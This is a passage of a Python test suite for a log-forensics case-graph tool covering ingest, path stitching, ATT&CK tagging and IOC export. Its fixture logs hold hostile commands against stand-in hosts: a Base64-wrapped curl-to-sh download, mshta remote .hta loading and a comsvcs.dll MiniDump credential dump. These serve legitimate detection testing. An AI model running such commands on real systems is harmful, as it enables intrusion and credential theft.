"""Unit, RPC, CLI, and live Go TUI PTY tests for `motlhala trace --db` Case Graph."""

from __future__ import annotations

import csv
import fcntl
import json
import os
import pty
import select
import struct
import subprocess
import sys
import tempfile
import termios
import time
import unittest

_SRC_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src"))
if _SRC_DIR not in sys.path:
    sys.path.insert(0, _SRC_DIR)

from motlhala import trace_db, trace_hunt


class TestTraceGraphDB(unittest.TestCase):
    def test_incremental_ingest_dedup_stitch_paths_and_rescan(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_cdb_") as tmp:
            db_p = os.path.join(tmp, "case.db")
            log1 = os.path.join(tmp, "web01.log")
            log2 = os.path.join(tmp, "pivot.log")

            with open(log1, "w", encoding="utf-8") as fh:
                fh.write(
                    "\n".join(
                        [
                            "2026-12-01 10:00:00 cat /opt/app/.env",
                            "2026-12-01 10:02:00 ssh svc_app@10.10.10.50",
                        ]
                    )
                    + "\n"
                )
            with open(log2, "w", encoding="utf-8") as fh:
                fh.write("2026-12-01 10:05:00 psql -h db01.corp.local -U postgres\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR

            # Ingest host 1
            p1 = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"web01:auth={log1}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p1.returncode, 0, p1.stderr)

            # Re-ingest same file -> 0 new events (idempotent)
            p1_dup = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"web01:auth={log1}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p1_dup.returncode, 0, p1_dup.stderr)
            self.assertIn("+0 event(s)", p1_dup.stderr)

            # Ingest host 2 (10.10.10.50) -> stitches web01 -> 10.10.10.50 -> db01.corp.local!
            p2 = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"10.10.10.50:db={log2}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p2.returncode, 0, p2.stderr)

            # Manual authoring: node, edge, event linked to trace + analyst note
            p_man_n = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p,
                    "--add-node", "artifact:ldap.py", "--severity", "critical", "--note", "manual IOC note",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_man_n.returncode, 0, p_man_n.stderr)

            p_man_e = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p,
                    "--add-edge", "host:web01", "DROPPED", "artifact:ldap.py",
                    "--ts", "2026-12-01 10:01:00",
                    "--event-text", "dropped ldap.py via webshell",
                    "--trace-id", "TRACE-EX01",
                    "--stage", "drop",
                    "--severity", "critical",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_man_e.returncode, 0, p_man_e.stderr)

            p_man_ev = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p,
                    "--add-event", "analyst confirmed webshell staging",
                    "--link-node", "artifact:ldap.py",
                    "--trace-id", "TRACE-EX01",
                    "--stage", "confirmed",
                    "--ts", "2026-12-01 10:01:30",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_man_ev.returncode, 0, p_man_ev.stderr)

            # Verify stitched chronological path & pivot
            with trace_db.TraceGraphDB(db_p) as db:
                paths = db.find_paths("web01", "db01.corp.local", chronological=True)
                self.assertGreaterEqual(len(paths), 1, paths)
                self.assertEqual(paths[0]["hops"], 2)
                rel_seqs = [[e["rel_type"] for e in p["edges"]] for p in paths]
                self.assertIn(["SSH_TO", "DB_ACCESS"], rel_seqs)

                # Reverse path should not exist
                self.assertEqual(db.find_paths("db01.corp.local", "web01"), [])

                detail = db.get_node_detail("artifact:ldap.py")
                self.assertIsNotNone(detail)
                self.assertEqual(detail["node"]["node_type"], "artifact")
                self.assertIn("manual IOC note", detail["node"]["notes"])
                self.assertGreaterEqual(len(detail["events"]), 2)
                self.assertTrue(any(t["trace_id"] == "TRACE-EX01" for t in detail["traces"]))

                # Verify CTE counts in list_nodes and edge_limit/total counts in get_node_detail
                nodes_list = db.list_nodes()
                by_key = {n["node_key"]: n for n in nodes_list}
                self.assertIn("artifact:ldap.py", by_key)
                self.assertGreaterEqual(by_key["artifact:ldap.py"]["in_degree"], 1)
                self.assertGreaterEqual(by_key["artifact:ldap.py"]["event_count"], 2)
                self.assertGreaterEqual(by_key["artifact:ldap.py"]["trace_count"], 1)

                web_full = db.get_node_detail("host:web01")
                self.assertIsNotNone(web_full)
                self.assertEqual(web_full["total_outbound"], len(web_full["outbound_edges"]))
                self.assertGreaterEqual(web_full["total_outbound"], 2)
                self.assertGreaterEqual(web_full["total_events"], len(web_full["events"]))
                web_cap = db.get_node_detail("host:web01", edge_limit=1)
                self.assertIsNotNone(web_cap)
                self.assertEqual(len(web_cap["outbound_edges"]), 1)
                self.assertEqual(web_cap["total_outbound"], web_full["total_outbound"])

                # Verify list_nodes limit capping
                limited_nodes = db.list_nodes(limit=1)
                self.assertEqual(len(limited_nodes), 1)
                self.assertGreater(len(nodes_list), 1)

                # Verify non-chronological frontier BFS path query as well
                paths_any = db.find_paths("web01", "db01.corp.local", chronological=False)
                self.assertGreaterEqual(len(paths_any), 1)
                self.assertEqual(paths_any[0]["hops"], 2)

                # Verify event list, sparkline summary, lead-up trace, and copyable extracts
                summary_ext = db.get_graph_summary()
                self.assertEqual(len(summary_ext["sparkline"]), 24)
                self.assertGreaterEqual(summary_ext["hosts_count"], 1)

                ev_list = db.list_events(query="ldap.py")
                self.assertGreaterEqual(ev_list["total"], 1)
                tgt_eid = ev_list["events"][-1]["id"]
                leadup = db.get_event_leadup(tgt_eid)
                self.assertIsNotNone(leadup)
                self.assertTrue(any(s["is_target"] for s in leadup["steps"]))
                self.assertGreaterEqual(len(leadup["steps"]), 2)

                ext_typ = os.path.join(tmp, "leadup.typ")
                ext_csv = os.path.join(tmp, "leadup.csv")
                r_typ = db.export_extract(scope="leadup", fmt="typst", out_path=ext_typ, event_id=tgt_eid)
                r_csv = db.export_extract(scope="pinned", fmt="csv", out_path=ext_csv, event_ids=[e["id"] for e in ev_list["events"]])
                self.assertGreaterEqual(r_typ["count"], 2)
                self.assertGreaterEqual(r_csv["count"], 1)
                with open(ext_typ, encoding="utf-8") as fh:
                    typ_txt = fh.read()
                self.assertIn("Copyable Evidence Table", typ_txt)
                self.assertIn("TARGET EVENT", typ_txt)
                with open(ext_csv, encoding="utf-8", newline="") as fh:
                    csv_rows = list(csv.DictReader(fh))
                self.assertGreaterEqual(len(csv_rows), 1)
                self.assertIn("event_text", csv_rows[0])

            # --rescan with a custom rule pack preserves manual nodes/edges/traces/notes!
            custom_rules = os.path.join(tmp, "custom.json")
            with open(custom_rules, "w", encoding="utf-8") as fh:
                json.dump(
                    {
                        "finding_rules": [
                            {
                                "id": "custom_env_hit",
                                "name": "Custom Env Check",
                                "category": "credential_access",
                                "severity": "critical",
                                "patterns": [r"\.env\b"],
                            }
                        ]
                    },
                    fh,
                )
            p_rescan = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--rules", custom_rules, "--rescan"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rescan.returncode, 0, p_rescan.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                rep = db.export_report()
                self.assertIn("custom_env_hit", {f.rule_id for f in rep.findings})
                detail_after = db.get_node_detail("artifact:ldap.py")
                self.assertIsNotNone(detail_after)
                self.assertIn("manual IOC note", detail_after["node"]["notes"])
                self.assertTrue(any(t["trace_id"] == "TRACE-EX01" for t in detail_after["traces"]))
                self.assertTrue(any(e["rel_type"] == "DROPPED" for e in detail_after["inbound_edges"]))

            # CLI queries + export from DB
            p_sum = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--graph-summary"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_sum.returncode, 0, p_sum.stderr)
            self.assertIn("Case Graph:", p_sum.stdout)

            p_path = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p,
                    "--path-from", "web01", "--path-to", "db01.corp.local", "--chronological",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_path.returncode, 0, p_path.stderr)
            self.assertIn("SSH_TO", p_path.stdout)
            self.assertIn("DB_ACCESS", p_path.stdout)

            out_csv = os.path.join(tmp, "case.csv")
            out_typ = os.path.join(tmp, "case.typ")
            out_md = os.path.join(tmp, "case.md")
            p_exp = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p,
                    "-o", out_csv, "--typst", out_typ, "--md", out_md,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_exp.returncode, 0, p_exp.stderr)
            for fp in (out_csv, out_typ, out_md):
                self.assertTrue(os.path.isfile(fp), fp)
            with open(out_csv, encoding="utf-8", newline="") as fh:
                self.assertGreaterEqual(len(list(csv.DictReader(fh))), 2)

    def test_rpc_roundtrip_and_go_tui_pty_smoke(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_rpc_") as tmp:
            db_p = os.path.join(tmp, "rpc.db")
            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR

            reqs = [
                {"id": 1, "method": "ping"},
                {"id": 2, "method": "add_node", "params": {"node_type": "host", "label": "web01", "severity": "high"}},
                {"id": 3, "method": "add_edge", "params": {"src": "host:web01", "rel_type": "SSH_TO", "dst": "ip:10.0.0.9", "event_text": "ssh root@10.0.0.9", "trace_id": "TR-1"}},
                {"id": 4, "method": "add_event", "params": {"text": "manual observation", "node_specs": ["host:web01"], "trace_id": "TR-1", "stage": "note"}},
                {"id": 5, "method": "summary"},
                {"id": 6, "method": "list_nodes", "params": {"node_type": "all"}},
                {"id": 7, "method": "node_detail", "params": {"node_ref": "host:web01"}},
                {"id": 8, "method": "find_paths", "params": {"src": "web01", "dst": "10.0.0.9"}},
                {"id": 9, "method": "export_outputs", "params": {"format": "csv", "path": os.path.join(tmp, "rpc.csv")}},
            ]
            proc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(proc.returncode, 0, proc.stderr)
            resps = [json.loads(ln) for ln in proc.stdout.splitlines() if ln.strip()]
            self.assertEqual(len(resps), len(reqs))
            for r in resps:
                self.assertTrue(r["ok"], r)
            self.assertEqual(resps[4]["result"]["nodes"], 2)
            self.assertEqual(resps[4]["result"]["edges"], 1)
            self.assertEqual(resps[7]["result"][0]["hops"], 1)
            self.assertTrue(os.path.isfile(os.path.join(tmp, "rpc.csv")))

            # Live PTY smoke test of compiled Go TUI binary if present
            tui_bin = os.path.abspath(os.path.join(_SRC_DIR, "..", "tui", "motlhala-tui"))
            if os.path.isfile(tui_bin) and os.access(tui_bin, os.X_OK):
                pid, fd = pty.fork()
                if pid == 0:
                    os.execvpe(
                        tui_bin,
                        [tui_bin, "--db", db_p, "--python", sys.executable, "--pythonpath", _SRC_DIR],
                        {**env, "TERM": "xterm-256color"},
                    )
                fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", 32, 110, 0, 0))
                out = b""

                def drain(sec: float) -> None:
                    nonlocal out
                    end = time.time() + sec
                    while time.time() < end:
                        r, _, _ = select.select([fd], [], [], 0.05)
                        if r:
                            try:
                                chunk = os.read(fd, 65536)
                                if not chunk:
                                    break
                                out += chunk
                            except OSError:
                                break

                drain(0.6)
                for key in (b"x", b"\x1b", b"2", b"\t", b"T", b"I", b"E", b"1", b"?", b"\x1b", b"q"):
                    os.write(fd, key)
                    drain(0.25)

                deadline = time.time() + 2.0
                exited = False
                st = 0
                while time.time() < deadline:
                    drain(0.05)
                    wp, st = os.waitpid(pid, os.WNOHANG)
                    if wp == pid:
                        exited = True
                        break
                if not exited:
                    os.kill(pid, 9)
                    _, st = os.waitpid(pid, 0)
                os.close(fd)
                rc = os.waitstatus_to_exitcode(st)
                decoded = out.decode("utf-8", errors="replace")
                self.assertEqual(rc, 0, f"TUI exited {rc}: {decoded[-400:]}")
                self.assertIn("MOTLHALA CASE GRAPH", decoded)
                self.assertIn("web01", decoded)
                self.assertNotIn("panic:", decoded)
                self.assertNotIn("Traceback", decoded)

    def test_tui_binary_stale_detection(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_tui_stale_") as tmp:
            go_file = os.path.join(tmp, "main.go")
            bin_file = os.path.join(tmp, "motlhala-tui")
            with open(go_file, "w", encoding="utf-8") as fh:
                fh.write("package main\n")
            with open(bin_file, "wb") as fh:
                fh.write(b"fakebin")

            # Binary newer than source -> not stale
            os.utime(go_file, (1_700_000_000, 1_700_000_000))
            os.utime(bin_file, (1_700_000_100, 1_700_000_100))
            self.assertFalse(trace_hunt._tui_binary_stale(tmp, bin_file))

            # Source newer than binary -> stale
            os.utime(go_file, (1_700_000_200, 1_700_000_200))
            self.assertTrue(trace_hunt._tui_binary_stale(tmp, bin_file))

    def test_base64_decoded_in_traces_search_and_extracts(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_b64_tui_") as tmp:
            db_p = os.path.join(tmp, "b64.db")
            log_p = os.path.join(tmp, "b64.log")
            # "curl http://evil.test/ldap.py -o /tmp/ldap.py"
            import base64
            payload = base64.b64encode(b"curl http://evil.test/ldap.py -o /tmp/ldap.py").decode("ascii")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(f"2026-12-01 10:00:00 echo {payload} | base64 -d | sh\n")
                fh.write("2026-12-01 10:01:00 python3 /tmp/ldap.py\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"web01:sh={log_p}", "--trace", "ldap.py"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                # Search inside decoded Base64 via list_events
                hits = db.list_events(query="evil.test")
                self.assertEqual(hits["total"], 1)
                self.assertIn("evil.test/ldap.py", hits["events"][0]["decoded_text"])

                # Trace steps under Graph Explorer node_detail expose event_decoded
                detail = db.get_node_detail("host:web01")
                self.assertIsNotNone(detail)
                self.assertGreaterEqual(len(detail["traces"]), 1)
                all_decoded = [st["event_decoded"] for tr in detail["traces"] for st in tr["steps"]]
                self.assertTrue(any("evil.test/ldap.py" in d for d in all_decoded), all_decoded)

                # Extract node_traces with include_decoded=True vs False
                typ_on = os.path.join(tmp, "tr_on.typ")
                csv_on = os.path.join(tmp, "tr_on.csv")
                typ_off = os.path.join(tmp, "tr_off.typ")
                csv_off = os.path.join(tmp, "tr_off.csv")
                nid = detail["node"]["id"]

                db.export_extract(scope="node_traces", fmt="typst", out_path=typ_on, node_id=nid, include_decoded=True)
                db.export_extract(scope="node_traces", fmt="csv", out_path=csv_on, node_id=nid, include_decoded=True)
                db.export_extract(scope="node_traces", fmt="typst", out_path=typ_off, node_id=nid, include_decoded=False)
                db.export_extract(scope="node_traces", fmt="csv", out_path=csv_off, node_id=nid, include_decoded=False)

                with open(typ_on, encoding="utf-8") as fh:
                    t_on = fh.read()
                self.assertIn("[B64 DECODED]", t_on)
                self.assertIn("Decoded Base64", t_on)
                self.assertIn("curl http://evil.test/ldap.py -o /tmp/ldap.py", t_on)

                with open(typ_off, encoding="utf-8") as fh:
                    t_off = fh.read()
                self.assertNotIn("Decoded Base64", t_off)
                self.assertNotIn("curl http://evil.test/ldap.py -o /tmp/ldap.py", t_off)

                with open(csv_on, encoding="utf-8", newline="") as fh:
                    rows_on = list(csv.DictReader(fh))
                self.assertTrue(any("curl http://evil.test/ldap.py -o /tmp/ldap.py" in r["decoded_text"] for r in rows_on))

                with open(csv_off, encoding="utf-8", newline="") as fh:
                    rows_off = list(csv.DictReader(fh))
                self.assertTrue(all(r["decoded_text"] == "" for r in rows_off))

    def test_mitre_attack_in_db_search_leadup_and_extracts(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_mitre_db_") as tmp:
            db_p = os.path.join(tmp, "mitre.db")
            log_p = os.path.join(tmp, "mitre.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-10 10:00:00 mshta.exe https://cdn.invalid/stage.hta\n")
                fh.write("2026-12-10 10:01:00 rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 640 C:\\Temp\\l.dmp full\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"wkst01:edr={log_p}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                hits = db.list_events(query="T1218.005")
                self.assertEqual(hits["total"], 1)
                ev0 = hits["events"][0]
                self.assertIn("T1218.005", ev0["mitre_techniques"])
                self.assertIn("Defense Evasion", ev0["mitre_tactics"])
                self.assertTrue(any(m["url"] == "https://attack.mitre.org/techniques/T1218/005/" for m in ev0["mitre_attack"]))

                all_evs = db.list_events()
                tgt_eid = all_evs["events"][-1]["id"]
                lu = db.get_event_leadup(tgt_eid)
                self.assertIsNotNone(lu)
                self.assertTrue(any("T1003.001" in s["mitre_techniques"] for s in lu["steps"]))

                detail = db.get_node_detail("host:wkst01")
                self.assertIsNotNone(detail)
                self.assertTrue(any(st.get("mitre_techniques") for tr in detail["traces"] for st in tr["steps"]))

                # Verify extracts carry ATT&CK links across all 4 formats
                ext_csv = os.path.join(tmp, "lu.csv")
                ext_typ = os.path.join(tmp, "lu.typ")
                ext_md = os.path.join(tmp, "lu.md")
                ext_json = os.path.join(tmp, "lu.json")
                db.export_extract(scope="leadup", fmt="csv", out_path=ext_csv, event_id=tgt_eid)
                db.export_extract(scope="leadup", fmt="typst", out_path=ext_typ, event_id=tgt_eid)
                db.export_extract(scope="leadup", fmt="md", out_path=ext_md, event_id=tgt_eid)
                db.export_extract(scope="leadup", fmt="json", out_path=ext_json, event_id=tgt_eid)

                with open(ext_csv, encoding="utf-8", newline="") as fh:
                    crows = list(csv.DictReader(fh))
                self.assertIn("mitre_urls", crows[0])
                self.assertTrue(any("https://attack.mitre.org/techniques/T1003/001/" in r["mitre_urls"] for r in crows))
                with open(ext_typ, encoding="utf-8") as fh:
                    self.assertIn("https://attack.mitre.org/techniques/T1003/001/", fh.read())
                with open(ext_md, encoding="utf-8") as fh:
                    self.assertIn("[`T1003.001`](https://attack.mitre.org/techniques/T1003/001/)", fh.read())
                with open(ext_json, encoding="utf-8") as fh:
                    jd = json.load(fh)
                self.assertTrue(any(s.get("mitre_attack") for s in jd["steps"]))

                # Verify get_mitre_breakdown() kill-chain ordering and mitre_filter pushdown
                mb = db.get_mitre_breakdown()
                self.assertGreaterEqual(mb["total_tactics"], 2)
                self.assertGreaterEqual(mb["total_techniques"], 2)
                tac_names = [t["tactic"] for t in mb["tactics"]]
                self.assertIn("Defense Evasion", tac_names)
                self.assertIn("Credential Access", tac_names)
                self.assertLess(tac_names.index("Defense Evasion"), tac_names.index("Credential Access"))
                t_mshta = next(t for t in mb["techniques"] if t["id"] == "T1218.005")
                self.assertEqual(t_mshta["url"], "https://attack.mitre.org/techniques/T1218/005/")
                self.assertIn("wkst01", t_mshta["hosts"])
                self.assertGreaterEqual(t_mshta["findings"], 1)

                by_id = db.list_events(mitre_filter="T1218.005")
                self.assertEqual(by_id["total"], 1)
                self.assertIn("mshta.exe", by_id["events"][0]["text"])

                by_tac = db.list_events(mitre_filter="Credential Access")
                self.assertEqual(by_tac["total"], 1)
                self.assertIn("comsvcs.dll", by_tac["events"][0]["text"])

            # Verify RPC round-trip for mitre_breakdown and list_events with mitre_filter
            reqs = [
                {"id": 1, "method": "mitre_breakdown"},
                {"id": 2, "method": "list_events", "params": {"mitre_filter": "T1218.005"}},
                {"id": 3, "method": "list_events", "params": {"mitre_filter": "Credential Access"}},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertEqual(len(resps), 3)
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertGreaterEqual(resps[0]["result"]["total_techniques"], 2)
            self.assertEqual(resps[1]["result"]["total"], 1)
            self.assertEqual(resps[2]["result"]["total"], 1)

    def test_db_and_rpc_selective_ioc_export(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_ioc_db_") as tmp:
            db_p = os.path.join(tmp, "ioc.db")
            log_p = os.path.join(tmp, "ioc.log")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-12-11 10:00:00 curl -s https://dl.evil.invalid/p.sh -o /tmp/p.sh\n")
                fh.write("2026-12-11 10:01:00 ssh admin@10.20.30.40\n")
                fh.write("2026-12-11 10:02:00 curl -s https://dl.evil.invalid/p2.sh -o /tmp/p2.sh\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            db_csv = os.path.join(tmp, "db_iocs.csv")
            p = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    "--db", db_p, f"app01:sh={log_p}",
                    "--extract", "fqdn,ip", "--extract-out", db_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)
            with open(db_csv, encoding="utf-8", newline="") as fh:
                rows = list(csv.DictReader(fh))
            pairs = {(r["ioc_type"], r["ioc_value"].lower()) for r in rows}
            self.assertIn(("fqdn", "dl.evil.invalid"), pairs)
            self.assertIn(("ip", "10.20.30.40"), pairs)

            # RPC export_iocs with mitre_filter=T1105 + unique=True
            rpc_csv = os.path.join(tmp, "rpc_iocs.csv")
            reqs = [
                {
                    "id": 1,
                    "method": "export_iocs",
                    "params": {
                        "ioc_types": "fqdn,ip",
                        "path": rpc_csv,
                        "unique": True,
                        "mitre_filter": "T1105",
                    },
                }
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resp = json.loads(p_rpc.stdout.strip())
            self.assertTrue(resp["ok"], resp)
            self.assertEqual(resp["result"]["count"], 1)
            with open(rpc_csv, encoding="utf-8", newline="") as fh:
                rrows = list(csv.DictReader(fh))
            self.assertEqual(len(rrows), 1)
            self.assertEqual(rrows[0]["ioc_value"], "dl.evil.invalid")
            self.assertEqual(rrows[0]["hit_count"], "2")
            self.assertIn("T1105", rrows[0]["mitre_techniques"])

    def test_multi_host_focus_queries_and_filtered_ioc_export(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_hosts_focus_") as tmp:
            db_p = os.path.join(tmp, "hosts.db")
            csv_p = os.path.join(tmp, "hosts.csv")
            with open(csv_p, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["ts", "host", "text"])
                w.writerow(["2026-12-12 09:00:00", "web01", "curl -s https://web-c2.invalid/p.sh -o /tmp/p.sh"])
                w.writerow(["2026-12-12 09:01:00", "app02", "mshta.exe https://app-c2.invalid/x.hta"])
                w.writerow(["2026-12-12 09:02:00", "db03", "ssh admin@10.30.30.30"])

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            p_ing = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    "--db", db_p, csv_p,
                    "--ts-col", "ts", "--host-col", "host", "--event-col", "text",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_ing.returncode, 0, p_ing.stderr)

            with trace_db.TraceGraphDB(db_p) as db:
                hs = db.list_hosts()
                self.assertEqual({h["host"] for h in hs}, {"web01", "app02", "db03"})

                s_one = db.get_graph_summary(hosts=["web01"])
                self.assertEqual(s_one["events"], 1)
                self.assertEqual(s_one["hosts_count"], 1)
                self.assertEqual(s_one["total_hosts"], 3)

                ev_two = db.list_events(hosts=["web01", "db03"])
                self.assertEqual(ev_two["total"], 2)
                self.assertEqual({e["host"] for e in ev_two["events"]}, {"web01", "db03"})

                mb_web = db.get_mitre_breakdown(hosts=["web01"])
                self.assertNotIn("T1218.005", {t["id"] for t in mb_web["techniques"]})

                nodes_web = db.list_nodes(hosts=["web01"])
                n_labels = {n["label"].lower() for n in nodes_web}
                self.assertIn("web01", n_labels)
                self.assertNotIn("app02", n_labels)

                foc_csv = os.path.join(tmp, "web01_iocs.csv")
                db.export_iocs_csv(["fqdn", "ip"], foc_csv, hosts=["web01"])
                with open(foc_csv, encoding="utf-8", newline="") as fh:
                    vals = {r["ioc_value"].lower() for r in csv.DictReader(fh)}
                self.assertIn("web-c2.invalid", vals)
                self.assertNotIn("app-c2.invalid", vals)
                self.assertNotIn("10.30.30.30", vals)

            # CLI --db --only-host --extract
            cli_csv = os.path.join(tmp, "cli_focus.csv")
            p_cli = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "trace",
                    "--db", db_p, "--only-host", "web01,db03",
                    "--extract", "fqdn,ip", "--extract-out", cli_csv,
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_cli.returncode, 0, p_cli.stderr)
            with open(cli_csv, encoding="utf-8", newline="") as fh:
                cvals = {r["ioc_value"].lower() for r in csv.DictReader(fh)}
            self.assertIn("web-c2.invalid", cvals)
            self.assertIn("10.30.30.30", cvals)
            self.assertNotIn("app-c2.invalid", cvals)

            # RPC list_hosts + export_iocs with hosts filter
            rpc_csv = os.path.join(tmp, "rpc_focus.csv")
            reqs = [
                {"id": 1, "method": "list_hosts"},
                {"id": 2, "method": "export_iocs", "params": {"ioc_types": "fqdn,ip", "path": rpc_csv, "hosts": ["app02"]}},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertEqual(len(resps[0]["result"]), 3)
            with open(rpc_csv, encoding="utf-8", newline="") as fh:
                rvals = {r["ioc_value"].lower() for r in csv.DictReader(fh)}
            self.assertEqual(rvals, {"app-c2.invalid"})

    def test_event_detail_and_rebuilt_files_rpcs(self) -> None:
        import base64

        with tempfile.TemporaryDirectory(prefix="mh_ev_rb_") as tmp:
            db_p = os.path.join(tmp, "evrb.db")
            log_p = os.path.join(tmp, "evrb.log")
            b64_sh = base64.b64encode(b"echo hello_from_drop\n").decode("ascii")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write(f"2026-12-12 09:00:00 echo {b64_sh} | base64 -d > /tmp/drop.sh\n")
                fh.write("2026-12-12 09:01:00 ssh admin@45.33.32.156\n")

            env = os.environ.copy()
            env["PYTHONPATH"] = _SRC_DIR
            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, f"web01:sh={log_p}"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)

            rb_dir = os.path.join(tmp, "rebuilt")
            ioc_csv = os.path.join(tmp, "ip_scope.csv")
            with trace_db.TraceGraphDB(db_p) as db:
                evs = db.list_events()["events"]
                det = db.get_event_detail(evs[0]["id"])
                self.assertIsNotNone(det)
                self.assertIn("base64 -d", det["event"]["text"])
                self.assertTrue(det["findings"])
                self.assertTrue(det["nodes"])

                rfiles = db.list_rebuilt_files(hosts=["web01"])
                self.assertTrue(any(f["path"] == "/tmp/drop.sh" for f in rfiles), rfiles)
                drop = next(f for f in rfiles if f["path"] == "/tmp/drop.sh")
                self.assertIn("hello_from_drop", drop["preview"])

                exp = db.export_rebuilt_files(rb_dir, hosts=["web01"], selected_keys=[drop["key"]])
                self.assertEqual(exp["count"], 1)
                self.assertTrue(os.path.isfile(exp["manifest_csv"]))

            reqs = [
                {"id": 1, "method": "event_detail", "params": {"event_id": evs[0]["id"]}},
                {"id": 2, "method": "list_rebuilt_files", "params": {"hosts": ["web01"]}},
                {"id": 3, "method": "export_rebuilt_files", "params": {"out_dir": os.path.join(tmp, "rb_rpc"), "hosts": ["web01"]}},
                {"id": 4, "method": "export_iocs", "params": {"ioc_types": "ip", "path": ioc_csv, "hosts": ["web01"]}},
            ]
            p_rpc = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                input="\n".join(json.dumps(r) for r in reqs) + "\n",
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p_rpc.returncode, 0, p_rpc.stderr)
            resps = [json.loads(ln) for ln in p_rpc.stdout.splitlines() if ln.strip()]
            self.assertTrue(all(r["ok"] for r in resps), resps)
            self.assertIn("base64 -d", resps[0]["result"]["event"]["text"])
            self.assertEqual(resps[2]["result"]["count"], 1)
            with open(ioc_csv, encoding="utf-8", newline="") as fh:
                irows = list(csv.DictReader(fh))
            self.assertEqual(irows[0]["ioc_value"], "45.33.32.156")
            self.assertEqual(irows[0]["ip_scope"], "internet (public)")

    def test_rebuilt_files_nested_b64_chinese_from_db_without_decoded_text(self) -> None:
        import base64

        def _b64(s: str) -> str:
